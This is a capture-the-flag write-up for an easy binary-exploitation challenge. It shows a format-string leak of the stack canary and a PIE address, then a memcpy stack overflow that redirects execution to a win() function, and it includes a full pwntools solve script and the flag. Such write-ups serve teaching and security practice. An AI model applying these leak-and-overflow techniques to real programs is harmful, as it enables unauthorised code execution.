# Lone Survivor

**Snyk Fetch the Flag 2026** | PWN | Easy

## What We're Working With

This challenge has a **win function** — a function literally called `win()` that does `system("cat flag.txt")`. You just need to figure out how to make the program jump to `win()` instead of returning normally.

```
$ objdump -t chall | grep win
0000000000001239 g     F .text  000000000000001d  win
```

In radare2 we can see exactly what it does:

```
$ r2 -q -c 'aaa; s sym.win; pdf' chall
  0x1239  lea rax, str.cat_flag.txt    ; "cat flag.txt"
  0x1244  mov rdi, rax
  0x1247  call sym.imp.system           ; system("cat flag.txt")
  0x1251  call sym.imp.exit
```

Just need to get there.

## The Protections

```
$ checksec chall
    PIE:      PIE enabled
    Stack:    Canary found
    NX:       NX enabled
```

Three things standing in our way:

1. **Stack Canary** — a random secret value on the stack. If you overflow a buffer and trash it, the program goes "nope, stack smashing detected" and crashes
2. **PIE** — the binary loads at a random address every time. So `win()` isn't always at `0x1239` — that's just the offset
3. **NX** — can't execute code on the stack (doesn't matter here since we have `win()`)

## The Vulnerabilities

The binary has a menu with 3 options:

1. **"Forge Armament"** — lets you write up to 256 bytes into a heap buffer
2. **"Ready Weapon"** — copies that heap buffer onto the stack with `memcpy` — **this is the overflow!**
3. **"Unleash"** — returns from the function (triggers our hijacked return address)

The stack buffer is only 0x50 (80) bytes before the canary, but the copy doesn't check size. So you can overwrite past the buffer, past the canary, past the saved base pointer, and right into the return address.

But there's also a **format string vulnerability** before the menu — your name input goes straight to `printf(name)`. Limited to 10 characters though.

## The Plan

We need to:
1. **Leak** the canary (so we can restore it and not crash)
2. **Leak** a PIE code address (so we can calculate where `win()` actually is)
3. **Overflow** the stack buffer with: padding + canary + junk RBP + `win()` address

### Leaking Everything in One Shot

The format string `%21$p%25$p` is **exactly 10 characters** and leaks both values:
- `%21$` = stack canary
- `%25$` = address of `main` (PIE code pointer)

How to find these offsets? In GDB, try `%1$p`, `%2$p`, `%3$p`... and look for:
- A value that ends in `00` and changes each run = canary (Linux always null-terminates the lowest byte)
- A value in the code range = PIE leak

### Sanity Checks

- Canary's lowest byte should be `0x00`
- PIE base should be page-aligned: `pie_base & 0xfff == 0`

### The Payload

Stack layout at the overflow point:

```
+------------------+
| stack_buf[0x48]  |  ← 72 bytes of padding
+------------------+
| canary (8 bytes) |  ← we restore it with our leaked value
+------------------+
| saved RBP        |  ← don't care, just put 0
+------------------+
| return address   |  ← overwrite with win()
+------------------+
```

```python
pie_base = main_addr - 0x12da
win_addr = pie_base + 0x1239

payload = b"A" * 0x48 + p64(canary) + p64(0) + p64(win_addr)
```

Then: Forge (write payload to heap) → Ready (memcpy to stack, overflow!) → Unleash (return through `win()`).

**Important:** The server is exec-based — new process per connection, so values change each time. Leak + exploit must happen in one connection.

## Solve Script

```python
from pwn import *
context.arch = 'amd64'

p = remote("TARGET_IP", TARGET_PORT)

# Leak canary + PIE
p.recvuntil(b"Wastes: ")
p.sendline(b"%21$p%25$p")
p.recvuntil(b"Hail to thee, ")
leak = p.recvuntil(b"Keeper", drop=True).decode().strip()
parts = leak.split("0x")
canary = int(parts[1], 16)
pie_base = int(parts[2], 16) - 0x12da
win = pie_base + 0x1239

# Forge: write payload to heap
p.sendlineafter(b"decree: ", b"1")
payload = b"A"*0x48 + p64(canary) + p64(0) + p64(win)
p.sendafter(b"salvation: ", payload.ljust(0x100, b"\x00"))

# Ready: memcpy overflow
p.sendlineafter(b"decree: ", b"2")

# Unleash: return through win()
p.sendlineafter(b"decree: ", b"3")
print(p.recvall(timeout=5).decode(errors='replace'))
```

## Result

```
flag{0h_L0n3_5urv1v3r_,_1_41w4y5_b3li3v3d_1n_y0u_...}
```

Nothing crazy here — it's actually a common pattern for easy PWN challenges. You have the `win()` function, all the offsets are in the binary itself. The addresses are randomized but once you know the offsets, you just leak one address and compute the rest. Just overflow the return address with `win()` and that's it. No ROP chains, no shellcode.

## Files

- [`solve_lone_survivor.py`](solve_lone_survivor.py) — full exploit
- [`chall`](chall) — challenge binary
- [`Dockerfile`](Dockerfile) — Docker environment
